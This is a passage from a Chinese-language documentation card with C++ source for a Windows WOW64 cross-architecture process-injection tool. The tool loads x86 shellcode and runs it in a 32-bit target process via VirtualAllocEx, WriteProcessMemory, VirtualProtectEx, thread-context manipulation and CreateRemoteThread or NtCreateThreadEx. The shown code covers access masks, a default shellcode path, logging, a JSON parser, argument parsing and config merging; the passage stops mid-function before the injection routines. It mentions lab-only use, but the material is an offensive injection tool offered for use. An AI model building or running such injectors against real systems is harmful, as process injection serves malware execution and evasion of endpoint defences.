条件：仅在已授权隔离靶场运行时查看；`stderr` 由操作者重定向到仅当前用户可读写的临时文件（如 `.\WOW64跨架构注入.exe --selftest 2> verify.jsonl`），可用 `jq -c . verify.jsonl` 逐行校验，测试后删除且不提交入库。
检测/噪声：这些 JSONL 是本程序自产日志，不是 Windows/Sysmon/EDR 系统遥测，不能作为检测数据源；日志不打印载荷原始字节、令牌或凭据，`msg` 中的 `eip/esp/peb32` 仅用于靶场核对地址是否落在 32 位范围。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部本地断言通过且 `Wow64DisableWow64FsRedirection` 在 x64 下返回失败；`--inspect-only` 对 WOW64 目标完成观测与原值回写并恢复挂起计数；完整模式完成架构/PEB/上下文核对、低 4GB RX 写入与 32 位远程线程创建，且观察窗口内新线程未以异常码退出 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数、缺值/空值、数值格式/范围非法、`log_level` 非枚举、路径超 260 字符、非自检模式未显式提供 `target_pid`/`target_tid`、PID≤4/为自身 PID 或 TID 为 0/为当前线程 TID、`--selftest` 与 `--inspect-only` 同用、完整模式未加 `--lab-owned`、显式配置文件不存在、载荷大小越界或为 `MZ` 文件、命中 `IsProcessCritical`/关键映像护栏（`E_ARG`）；`OpenProcess` 报 `ERROR_INVALID_PARAMETER` 表明目标 PID 已不存在、载荷文件不存在（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `CreateToolhelp32Snapshot` 失败、`SuspendThread`/`ResumeThread` 非权限类失败、`VirtualAllocEx` 非权限失败（如目标内存耗尽）或短写/非权限写失败、`VirtualProtectEx`/`FlushInstructionCache` 非权限失败、`CreateRemoteThread`/`NtCreateThreadEx` 非权限失败（含非 `0xC0000022` 的非零 `NTSTATUS`）、未预期 C++ 异常或 SEH（`/EHsc` 下未知异常兜底归 2） |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、空文件、超 1 MiB、重复键、顶层非对象或尾随字符（`E_JSON`）；JSON/环境字段类型不符、`IsWow64Process2`/`NtQueryInformationProcess(ProcessWow64Information=26)` 返回非 0 `NTSTATUS`（非权限类）或 `peb32` 为空/超 4GB、`ReadProcessMemory` 读 PEB 字段失败或短读、TID 不属于 `<TARGET_PID>`、目标非 WOW64（完整模式拒绝或 `--inspect-only` 实测 `Wow64GetThreadContext` 返回 `ERROR_INVALID_PARAMETER`）、WOW64 上下文读取/原值回写非权限失败、`VirtualAllocEx` 地址未落在低 4GB、远程线程在观察窗口内以 `≥0xC0000000` 异常状态码退出（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件读取被拒（`ERROR_ACCESS_DENIED`），或 `OpenProcess`/`OpenThread`/`SuspendThread`/`ResumeThread`/`Wow64GetThreadContext`/`Wow64SetThreadContext`/`WriteProcessMemory`/`VirtualProtectEx`/`NtCreateThreadEx`（`0xC0000022`）返回 `ERROR_ACCESS_DENIED`（5）等权限拒绝（PPL、跨完整性级别、EDR 句柄拦截等） |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS WOW64跨架构注入.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 本机工具命令提示符；Windows SDK 10.0.22621；输出 `WOW64跨架构注入.exe`，`.exe`/`.obj` 编译产物不提交）。

校验：`WOW64跨架构注入.exe --selftest`（离线自检：不打开目标进程、不分配远程内存、不读写目标上下文；期望 `stdout` 输出 `selftest ok:` 摘要行、退出码 0；另用 `jq -e . cskf.json >/dev/null` 校验示例 JSON、用 `WOW64跨架构注入.exe --selftest 2> verify.jsonl` 配合 `jq -c . verify.jsonl` 校验日志 JSONL；本卡证据状态为文档核对，未实机执行）。

## 代码单元

源码按职责分为 13 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `// WOW64跨架构注入.cpp 第 n/13 段` 标注注释）即得完整单文件程序 `WOW64跨架构注入.cpp`。第 1–5 段为编译期常量、日志、JSON 解析与四层配置合并，第 6–7 段为架构/PEB 读取与 WOW64 重定向换算，第 8–11 段为模块/TID 观测、上下文契约演示、低 4GB 内存写入与远程线程创建，第 12–13 段为离线自检与目标流程编排/入口。

### 1. 文件头、编译期位数断言、常量与默认宏

本段给出 `WOW64跨架构注入.cpp` 的编译宏、标准库与 Win32 头文件集合、x64 指针宽度静态断言、跨架构调用用到的常量与句柄权限掩码、D02 四层注入的编译期默认宏、若干运行时解析 API 的函数指针类型以及受控异常 `CardError` 与句柄 RAII 包装 `HandleGuard`。`WOW64跨架构注入.cpp` 只允许用 x64 工具集编译，32 位编译会在 `static_assert` 直接失败。

```cpp
// WOW64跨架构注入.cpp 第 1/13 段：文件头、编译期位数断言、常量与默认宏
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：IsProcessCritical 等 API 需要 >= 0x0603
#endif
#include <windows.h>
#include <tlhelp32.h>        // CreateToolhelp32Snapshot / Module32FirstW / Thread32First
#include <algorithm>
#include <chrono>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <exception>
#include <string>
#include <utility>
#include <vector>
static_assert(sizeof(void*) == 8 && sizeof(ULONG_PTR) == 8, "R-C2X-163 injector must be compiled as x64");
namespace {
// 常量集中定义：Machine 取值来自 winnt.h；ProcessWow64Information=26 为未公开枚举数值。
constexpr uint16_t kMachineI386 = IMAGE_FILE_MACHINE_I386;   // 0x014C，WOW64 x86 目标
constexpr uint32_t kInfoClassWow64 = 26;                      // ProcessWow64Information
constexpr uint64_t kPeb32ImageBaseOffset = 0x08ULL;           // PEB32.ImageBaseAddress 字节偏移
constexpr uint64_t kFourGb = 0x100000000ULL;                  // 4GB 上界（不含）
constexpr DWORD kMaxConfigBytes = 1048576;                    // D02 配置上限 1 MiB
constexpr DWORD kMaxShellcodeBytes = 16777216;                // D02 载荷上限 16 MiB
// OpenProcess 权限掩码：完整 0x143A 与只读检查 0x1410；OpenThread 0x001A 与只读上下文 0x0008。
constexpr DWORD kProcAccessFull = PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_READ |
    PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION;
constexpr DWORD kProcAccessInspect = PROCESS_VM_READ | PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION;
constexpr DWORD kThreadAccessCtx = THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME;
// D02 编译期默认宏：字符串宏带双引号，数字宏不带引号；均可由 cl /D 在编译时覆盖。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_TARGET_TID_DEFAULT
#define CSKF_TARGET_TID_DEFAULT 4321
#endif
#ifndef CSKF_SHELLCODE_X86_FILE_DEFAULT
#define CSKF_SHELLCODE_X86_FILE_DEFAULT "./payload/shellcode_x86.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
// 运行时动态解析的 API 函数指针类型；Nt* 原型按 ntdll 调用约定声明，避免依赖私有头文件。
using PFN_NT_QUERY_INFO = NTSTATUS (NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using PFN_NT_CREATE_THREAD_EX = NTSTATUS (NTAPI*)(PHANDLE, ACCESS_MASK, PVOID, HANDLE,
    LPTHREAD_START_ROUTINE, PVOID, ULONG, ULONG_PTR, ULONG_PTR, ULONG_PTR, PVOID);
using PFN_IS_WOW64_PROCESS2 = BOOL (WINAPI*)(HANDLE, USHORT*, USHORT*);
using PFN_FS_REDIR = BOOL (WINAPI*)(PBOOL);        // Wow64DisableWow64FsRedirection(PBOOL OldValue)
using PFN_FS_REDIR_REVERT = BOOL (WINAPI*)(BOOL);  // Wow64RevertWow64FsRedirection(BOOL OldValue)：按值接收旧状态
// CardError：受控异常；code 为 D02 第 5.1 节退出码（0–4），shortCode 为第 5.2 节短码，detail 写 fatal 的 err。
struct CardError : std::exception {
    int code; std::string shortCode, detail;
    CardError(int c, std::string sc, std::string d) : code(c), shortCode(std::move(sc)), detail(std::move(d)) {}
    const char* what() const noexcept override { return detail.c_str(); }
};
// HandleGuard：管理本进程持有的内核句柄；析构时若句柄非空且非 INVALID_HANDLE_VALUE 则 CloseHandle，不抛异常。
struct HandleGuard {
    HANDLE h;
    explicit HandleGuard(HANDLE handle = nullptr) : h(handle) {}
    ~HandleGuard() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
    HandleGuard(const HandleGuard&) = delete;
    HandleGuard& operator=(const HandleGuard&) = delete;
};
int g_logThreshold = 1;  // 日志过滤阈值：0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
```
条件：见卡头前提；本段另需 MSVC 19.3x x64 工具集与 Windows SDK 10.0.22621，`_WIN32_WINNT` 须在 `windows.h` 之前定义。
检测/噪声：无独立行为，随主流程触发；本段只有编译期声明与静态存储，不打开句柄、不写文件、不产生系统遥测。

### 2. JSON Lines 日志与文本/错误辅助函数

本段实现 `stderr` 上的 D02 第 4 节 JSON Lines 输出（`emitLog`，`component` 固定 `wow64inj`，固定字段齐全、不新增扩展字段），以及大小写折叠（仅折叠 ASCII A–Z，避免破坏 UTF-8 多字节序列）、十六进制格式化、JSON 字符串转义、UTC 时间戳、宽字符转换和 Win32 错误到 D02 退出码的映射辅助。所有日志写失败均不改变程序退出码。

```cpp
// WOW64跨架构注入.cpp 第 2/13 段：JSON Lines 日志与文本/错误辅助函数
// lowerAscii：把 ASCII 大写字母转为小写；输入任意字节串，返回新字符串，非 ASCII 字节原样保留（避免破坏 UTF-8 续字节）。
std::string lowerAscii(const std::string& s) {
    std::string out = s;
    for (char& ch : out) { if (ch >= 'A' && ch <= 'Z') ch = static_cast<char>(ch - 'A' + 'a'); }
    return out;
}
// hexU64：把无符号 64 位整数格式化为 0x 前缀十六进制文本，供日志输出地址、机器类型与 NTSTATUS；输入 v，返回字符串，不失败。
std::string hexU64(uint64_t v) {
    char b[24]; std::snprintf(b, sizeof(b), "0x%llx", static_cast<unsigned long long>(v));
    return b;
}
// levelOf：解析 D02 日志级别名；输入字符串，返回 0..3，非法枚举返回 -1 由调用方归类。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义引号、反斜杠与 C0 控制字符；输入原始字符串，返回不含外层引号的 JSON 片段。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：读取系统时钟生成 RFC 3339 UTC 毫秒时间戳（带 Z）；输入无，返回字符串，失败时使用零初始化时间结构。
std::string utcNow() {
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::system_clock::now().time_since_epoch()).count();
    std::time_t sec = static_cast<std::time_t>(ms / 1000); std::tm tmv{};
    gmtime_s(&tmv, &sec); char b[40];
    std::snprintf(b, sizeof(b), "%04d-%02d-%02dT%02d:%02d:%02d.%03lldZ",
        tmv.tm_year + 1900, tmv.tm_mon + 1, tmv.tm_mday, tmv.tm_hour, tmv.tm_min, tmv.tm_sec,
        static_cast<long long>(ms % 1000));
    return b;
}
// emitLog：向 stderr 写一条 D02 JSON Lines；lvl 为级别阈值，低于 g_logThreshold 丢弃；可选 err/bytes/durationMs 在不适用时不输出。
// 失败分支：msg/err 截断到 240/200 字符；fprintf/fflush 失败忽略，绝不让日志异常改变业务退出码；不打印载荷原始字节。
void emitLog(int lvl, const char* levelName, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1, long long durationMs = -1) {
    if (lvl < g_logThreshold) return;  // 低于当前日志阈值的直接丢弃
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + levelName +
        "\",\"component\":\"wow64inj\",\"event\":\"" + event +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 240)) + "\"";
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 200)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    std::fprintf(stderr, "%s\n", (line + "}").c_str()); std::fflush(stderr);
}
// winErr：把 Win32 错误码格式化为固定十进制文本，避免 FormatMessage 本地化差异；输入错误码，返回字符串。
std::string winErr(DWORD e) { return "Win32 error " + std::to_string(static_cast<unsigned long>(e)); }
// toWide：把窄字符串按系统 ANSI 代码页（CP_ACP）转 UTF-16；输入字符串，返回 wstring，空串或转换失败返回空串。
std::wstring toWide(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_ACP, 0, s.c_str(), -1, nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_ACP, 0, s.c_str(), -1, &w[0], n);
    w.resize(static_cast<size_t>(n - 1)); return w;
}
// throwWin32：把 Win32 API 失败映射为 CardError；输入默认退出码/短码、动作说明和 GetLastError() 值，不返回。
// ERROR_ACCESS_DENIED(5) 统一升级为退出码 4（E_PERM）；其余按调用方给定的默认 code/shortCode 抛出。
[[noreturn]] void throwWin32(int code, const char* sc, const std::string& what, DWORD err) {
    if (err == ERROR_ACCESS_DENIED) throw CardError(4, "E_PERM", what + ": " + winErr(err));
    throw CardError(code, sc, what + ": " + winErr(err));
}
```
条件：见卡头前提；本段另需 `stderr` 可写（写失败被忽略）；`CP_ACP` 窄字符转换要求含非 ASCII 字符的路径优先经 JSON 提供并在目标系统代码页可表示。
检测/噪声：`emitLog` 只产生程序自产的 `stderr` 文本行（由 shell 重定向落盘时才涉及文件写），不触碰目标进程，不是系统遥测。

### 3. 最小严格 JSON 解析器（仅提取本卡 4 个字段）

本段实现 `MiniJson`：对配置文本做递归下降语法校验，拒绝 BOM 之外的语法错误、重复键、尾随逗号、控制字符、孤立代理项与深度超过 64 的嵌套；顶层对象中的 `target_pid`、`target_tid`、`shellcode_x86_file`、`log_level` 保存原始标量类型标记（字符串或数字 token），布尔/`null`/对象/数组值只记 `present` 且不置 `isString`/`isNumber`，由第 5 段按 `E_VERIFY` 拒绝。未知字段计入 `unknownCount`，不保存字段值。

```cpp
// WOW64跨架构注入.cpp 第 3/13 段：最小严格 JSON 解析器（仅提取本卡 4 个字段）
// FieldSlot：一个顶层字段的解析结果；isString 与 isNumber 互斥，两者均 false 表示 JSON 值为布尔/null/复合类型。
struct FieldSlot { bool present = false, isString = false, isNumber = false; std::string str; };
// ParsedJson：顶层对象解析结果集合与未知字段计数；fields 不保留重复键（解析阶段已拒绝重复键）。
struct ParsedJson { std::vector<std::pair<std::string, FieldSlot>> fields; size_t unknownCount = 0; };
// findJsonField：在解析结果中按键名精确查找；输入 ParsedJson、键名与输出槽，命中返回 true 并复制槽，否则返回 false。
bool findJsonField(const ParsedJson& pj, const std::string& key, FieldSlot& out) {
    for (const auto& kv : pj.fields) { if (kv.first == key) { out = kv.second; return true; } }
    return false;
}
// MiniJson：RFC 8259 子集严格校验器；s 为外部文本引用，p 为游标，结果写入 out 引用，构造函数不复制文本。
struct MiniJson {
    const std::string& s; size_t p = 0; ParsedJson& out;
    MiniJson(const std::string& text, ParsedJson& res) : s(text), out(res) {}
    // ws：跳过 JSON 允许的四种空白字符（空格、TAB、CR、LF），不修改其它字符。
    void ws() { while (p < s.size() && (s[p] == ' ' || s[p] == '\t' || s[p] == '\r' || s[p] == '\n')) ++p; }
    // hex4：读取 4 位十六进制码元写入 out；不足 4 位或含非十六进制字符返回 false，游标位置由调用方中止。
    bool hex4(unsigned int& out) {
        if (p + 4 > s.size()) return false;
        out = 0;
        for (int i = 0; i < 4; ++i) {
            char c = s[p++]; int d = (c >= '0' && c <= '9') ? c - '0' :
                (c >= 'a' && c <= 'f') ? c - 'a' + 10 : (c >= 'A' && c <= 'F') ? c - 'A' + 10 : -1;
            if (d < 0) return false;
            out = (out << 4) | static_cast<unsigned int>(d);
        }
        return true;
    }
    // appendUtf8：把已排除代理项的 Unicode 码点编码为 1–4 字节 UTF-8 追加到 o；输入码点与输出串，无失败分支。
    static void appendUtf8(std::string& o, unsigned int cp) {
        unsigned int n = cp <= 0x7F ? 1 : cp <= 0x7FF ? 2 : cp <= 0xFFFF ? 3 : 4;
        for (unsigned int k = 1; k < n; ++k) o += static_cast<char>(0x80 | ((cp >> (6 * (n - 1 - k))) & 0x3F));
        o += static_cast<char>((n == 1 ? 0 : (0xFF << (8 - n)) & 0xFF) | (cp >> (6 * (n - 1))));
    }
    // parseString：解析带双引号的 JSON 字符串到 out；未闭合、原始控制字符、非法转义或孤立代理项返回 false。
    bool parseString(std::string& outStr) {
        if (p >= s.size() || s[p++] != '"') return false;
        outStr.clear();
        while (p < s.size()) {
            unsigned char c = static_cast<unsigned char>(s[p++]);
            if (c == '"') return true;
            if (c < 0x20) return false;  // JSON 字符串内禁止未转义的 C0 控制字符
            if (c != '\\') { outStr += static_cast<char>(c); continue; }
            if (p >= s.size()) return false;
            char e = s[p++];
            switch (e) {
                case '"': outStr += '"'; break; case '\\': outStr += '\\'; break;
                case '/': outStr += '/'; break; case 'b': outStr += '\b'; break;
                case 'f': outStr += '\f'; break; case 'n': outStr += '\n'; break;
                case 'r': outStr += '\r'; break; case 't': outStr += '\t'; break;
                case 'u': {
                    unsigned int cp = 0, lo = 0;
                    if (!hex4(cp)) return false;
                    if (cp >= 0xD800 && cp <= 0xDBFF) {  // 高代理后必须紧跟 \uDC00..\uDFFF
                        if (p + 2 > s.size() || s[p] != '\\' || s[p + 1] != 'u') return false;
                        p += 2; if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                        cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                    } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 孤立低代理非法
                    appendUtf8(outStr, cp); break;
                }
                default: return false;
            }
        }
        return false;
    }
    // parseNumberToken：校验 JSON number 语法（禁前导零、必须有整数位）并把原文写入 raw；语法不符返回 false。
    bool parseNumberToken(std::string& raw) {
        size_t start = p; if (p < s.size() && s[p] == '-') ++p;
        if (p >= s.size()) return false;
        if (s[p] == '0') ++p;  // 前导零只允许单独的 0，后续非数字字符由分隔符检查把关
        else { size_t d0 = p; while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p; if (p == d0) return false; }
        if (p < s.size() && s[p] == '.') {
            ++p; size_t d0 = p;
            while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p;
            if (p == d0) return false;  // 小数点后至少一位数字
        }
        if (p < s.size() && (s[p] == 'e' || s[p] == 'E')) {
            ++p; if (p < s.size() && (s[p] == '+' || s[p] == '-')) ++p;
            size_t d0 = p; while (p < s.size() && s[p] >= '0' && s[p] <= '9') ++p;
            if (p == d0) return false;
        }
        raw = s.substr(start, p - start); return true;
    }
    // parseObj：解析以当前 '{' 起始的对象；isTop 为 true 时收集已知字段槽，任何层级重复键均拒绝并返回 false。
    bool parseObj(int depth, bool isTop) {
        ++p; ws(); std::vector<std::string> seen;
        if (p < s.size() && s[p] == '}') { ++p; return true; }
        for (;;) {
            std::string key; ws();
            if (!parseString(key) || std::find(seen.begin(), seen.end(), key) != seen.end()) return false;
            seen.push_back(key); ws();
            if (p >= s.size() || s[p++] != ':') return false;
            FieldSlot slot; if (!parseValue(isTop ? &slot : nullptr, depth)) return false;
            if (isTop) {
                bool known = (key == "target_pid" || key == "target_tid" || key == "shellcode_x86_file" || key == "log_level");
                if (known) out.fields.emplace_back(key, slot); else ++out.unknownCount;
            }
            ws(); if (p >= s.size()) return false;
            if (s[p] == '}') { ++p; return true; }
            if (s[p] != ',') return false; ++p;  // 逗号后必须还有键值对，尾随逗号会被下一轮 parseString 拒绝
        }
    }
    // parseValue：按当前字符分派字符串、字面量、对象、数组或数字解析；out 非空时记录顶层标量的类型标记与文本。
    bool parseValue(FieldSlot* slot, int depth) {
        if (depth > 64) return false;  // 限制嵌套深度防栈耗尽
        ws(); if (p >= s.size()) return false; char c = s[p];
        if (c == '"') {
            std::string v; if (!parseString(v)) return false;
            if (slot) { *slot = FieldSlot(); slot->present = true; slot->isString = true; slot->str = v; }
            return true;
        }
        if (c == '{') return parseObj(depth + 1, false);  // 嵌套对象只校验语法不收集字段
        if (c == '[') {
            ++p; ws(); if (p < s.size() && s[p] == ']') { ++p; return true; }
            for (;;) {
                if (!parseValue(nullptr, depth + 1)) return false;
                ws(); if (p >= s.size()) return false;
                if (s[p] == ']') { ++p; return true; }
                if (s[p] != ',') return false; ++p;
            }
        }
        std::string litStr;  // 处理 true/false/null：顶层已知字段拿到时 isString/isNumber 均为 false，后续判类型不符
        if (c == 't') litStr = "true"; else if (c == 'f') litStr = "false"; else if (c == 'n') litStr = "null";
        if (!litStr.empty()) {
            if (s.compare(p, litStr.size(), litStr) != 0) return false;
            p += litStr.size();
            if (slot) { *slot = FieldSlot(); slot->present = true; slot->str = litStr; }
            return true;
        }
        std::string num; if (!parseNumberToken(num)) return false;
        if (slot) { *slot = FieldSlot(); slot->present = true; slot->isNumber = true; slot->str = num; }
        return true;
    }
    // parse：解析整个配置文本；顶层必须是对象且游标最终落在文本末尾（允许末尾空白），否则返回 false。
    bool parse() { ws(); if (p >= s.size() || s[p] != '{' || !parseObj(1, true)) return false; ws(); return p == s.size(); }
};
```
条件：见卡头前提；本段为纯内存解析，输入文本须已由上层完成 BOM 与 UTF-8 校验并限制在 1 MiB 以内；`MiniJson` 持有引用期间文本须保持存活。
检测/噪声：无独立行为，随主流程（配置合并与 `--selftest` 本地解析断言）触发；纯内存计算，不产生文件、进程或目标内存事件。
### 4. UTF-8 校验与命令行解析

本段提供 RFC 3629 `validUtf8` 编码检查（拒绝过长编码、超 U+10FFFF 与代理区码点）和命令行层解析。`parseArgs` 只收集命令行层的显式输入并标记模式开关，不读环境变量与 JSON（合并与最终校验在第 5 段统一完成），确保命令行 > 环境变量 > JSON > 默认宏的优先级不被破坏。`--help` 打印用法后直接退出 0。

```cpp
// WOW64跨架构注入.cpp 第 4/13 段：UTF-8 校验与命令行解析
// validUtf8：按 RFC 3629 逐码点校验输入是否为合法 UTF-8；返回 true 表示全部码点合法，false 表示截断、续字节非法、过长编码或越界。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接跳过
        // 首字节决定序列长度 2/3/4；0x80..0xBF 孤立续字节与 0xF8 以上非法
        size_t n = (c & 0xE0) == 0xC0 ? 2 : (c & 0xF0) == 0xE0 ? 3 : (c & 0xF8) == 0xF0 ? 4 : 0;
        if (!n || i + n > s.size()) return false;
        unsigned int cp = c & (0x7F >> n);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;  // 续字节必须为 10xxxxxx
            cp = (cp << 6) | (d & 0x3F);
        }
        // 拒绝过长编码、>U+10FFFF 与 D800..DFFF UTF-16 代理区码点
        if ((n == 2 && cp < 0x80) || (n == 3 && cp < 0x800) || (n == 4 && cp < 0x10000) ||
            cp > 0x10FFFF || (cp >= 0xD800 && cp <= 0xDFFF)) return false;
        i += n;
    }
    return true;
}
// Options：命令行层解析结果；数值占位符用原始字符串暂存，explicitConfig/cliLogLevel 标记命令行是否显式给出。
struct Options {
    std::string configPath, logLevel, pidArg, tidArg, shellArg;
    bool explicitConfig = false, cliLogLevel = false;
    bool selftest = false, inspectOnly = false, labOwned = false, useNtCreate = false;
};
// parseU32：解析纯十进制无符号 32 位整数；拒绝空串、非数字字符与超过 4294967295 的溢出值，成功返回 true 并写 out。
bool parseU32(const std::string& s, uint32_t& out) {
    if (s.empty()) return false;
    uint64_t v = 0;
    for (char c : s) {
        if (c < '0' || c > '9') return false;  // 只允许十进制数字，不接受负号/空格/0x 前缀
        v = v * 10 + static_cast<uint64_t>(c - '0');
        if (v > 0xFFFFFFFFULL) return false;   // 提前判溢出防止回绕
    }
    out = static_cast<uint32_t>(v); return true;
}
// usage：向 stdout 打印本卡模式与参数用法，无输入与返回值，不访问系统状态。
void usage() {
    std::printf("WOW64 cross-architecture injection (R-C2X-163, isolated lab only)\n"
        "  --config <file> --log-level <DEBUG|INFO|WARN|ERROR>\n"
        "  --target-pid <pid> --target-tid <tid> --shellcode-x86-file <path>\n"
        "  --selftest            offline local checks only (no OpenProcess/OpenThread)\n"
        "  --inspect-only        read-only PEB/module view + context roundtrip probe\n"
        "  --lab-owned           confirm target is operator-owned lab process (inject mode)\n"
        "  --use-ntcreate        create remote thread via NtCreateThreadEx instead of CreateRemoteThread\n"
        "  --help                show this help and exit 0\n");
}
// parseArgs：扫描 argv 填充 Options；未知参数或缺值抛 CardError(1,"E_ARG")；--help 打印后 std::exit(0)。
Options parseArgs(int argc, char** argv) {
    Options o;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        // need 取下一个 argv 元素作为参数值并推进下标；缺值抛 E_ARG(1)，拒绝空值。
        auto need = [&](const char* name) -> std::string {
            if (i + 1 >= argc || !argv[i + 1] || !*argv[i + 1])
                throw CardError(1, "E_ARG", std::string(name) + " requires a non-empty value");
            return argv[++i];
        };
        if (a == "--help") { usage(); std::exit(0); }
        else if (a == "--selftest") o.selftest = true;
        else if (a == "--inspect-only") o.inspectOnly = true;
        else if (a == "--lab-owned") o.labOwned = true;
        else if (a == "--use-ntcreate") o.useNtCreate = true;
        else if (a == "--config") { o.configPath = need("--config"); o.explicitConfig = true; }
        else if (a == "--log-level") { o.logLevel = need("--log-level"); o.cliLogLevel = true; }
        else if (a == "--target-pid") o.pidArg = need("--target-pid");
        else if (a == "--target-tid") o.tidArg = need("--target-tid");
        else if (a == "--shellcode-x86-file") o.shellArg = need("--shellcode-x86-file");
        else throw CardError(1, "E_ARG", "unknown argument: " + a);
    }
    return o;
}
```
条件：见卡头前提；本段只读 `argv` 并在 `--help` 时向 `stdout` 写文本，不打开目标进程或文件。
检测/噪声：本段自身无系统遥测；若 `--selftest` 与 `--inspect-only` 同时给出或带未知参数，随后在配置合并/入口校验阶段抛 `E_ARG`（1）并输出 `fatal` 日志。

### 5. 四层配置合并与严格校验

本段定义合并后的 `RuntimeConfig` 并实现 D02 四层合并。数字字段对「来源不同」采用不同错误归类：命令行格式/越界错误归 `E_ARG`（1），环境变量数字解析失败与 JSON 类型不符归 `E_VERIFY`（3），JSON 数字 token 为负数、小数、指数形式或超 uint32 归 `E_ARG`（1）。非自检模式强制要求 `target_pid` 与 `target_tid` 来自默认宏以外的显式来源，防止把示意值 `1234`/`4321` 误当真实目标打开。

```cpp
// WOW64跨架构注入.cpp 第 5/13 段：四层配置合并与严格校验
// RuntimeConfig：四层合并并校验后的最终运行参数；explicitPid/explicitTid 记录 PID/TID 是否由默认宏以外的层显式提供。
struct RuntimeConfig {
    uint32_t pid = 0, tid = 0; std::string shellPath, logLevel, configPath;
    bool explicitPid = false, explicitTid = false, jsonLoaded = false;
};
// mergeU32：按命令行 > CSKF_* 环境变量 > JSON 数字 > 编译默认宏合并 uint32 字段；explicitOut 返回是否来自非默认宏层。
// 失败分支：JSON 非数字类型归 E_VERIFY(3)；JSON 负数/小数/指数或越界归 E_ARG(1)；环境变量非纯数字归 E_VERIFY(3)；命令行格式/越界归 E_ARG(1)。
uint32_t mergeU32(const std::string& key, const char* envName, const std::string& cliVal,
                  const ParsedJson& pj, uint32_t macroDef, bool& explicitOut) {
    std::string raw; int source = 0;  // source：0=宏默认, 1=命令行, 2=环境变量, 3=JSON
    if (!cliVal.empty()) { raw = cliVal; source = 1; }
    else {
        const char* ev = std::getenv(envName);  // 空环境变量视为未设置，继续向下层合并
        if (ev && *ev) { raw = ev; source = 2; }
        else {
            FieldSlot fs;
            if (findJsonField(pj, key, fs) && fs.present) {
                if (!fs.isNumber) throw CardError(3, "E_VERIFY", key + " must be a JSON integer number");
                raw = fs.str; source = 3;
            }
        }
    }
    if (source == 0) { explicitOut = false; return macroDef; }  // 四层都未提供时使用编译期默认宏
    explicitOut = true; uint32_t v = 0;
    if (!parseU32(raw, v)) {
        // CLI(1) 与 JSON(3) 的值格式/范围问题归 E_ARG(1)；环境变量(2) 解析失败按 D02 归 E_VERIFY(3)。
        int code = (source == 2) ? 3 : 1;
        throw CardError(code, code == 3 ? "E_VERIFY" : "E_ARG", key + " invalid uint32 value");
    }
    return v;
}
// mergeStr：按四层顺序合并字符串字段；JSON 字段若存在但非字符串抛 E_VERIFY(3)，其余各层空串视为未提供并落到下一层。
std::string mergeStr(const std::string& key, const char* envName, const std::string& cliVal,
                     const ParsedJson& pj, const char* macroDef) {
    if (!cliVal.empty()) return cliVal;
    const char* ev = std::getenv(envName); if (ev && *ev) return ev;
    FieldSlot fs;
    if (findJsonField(pj, key, fs) && fs.present) {
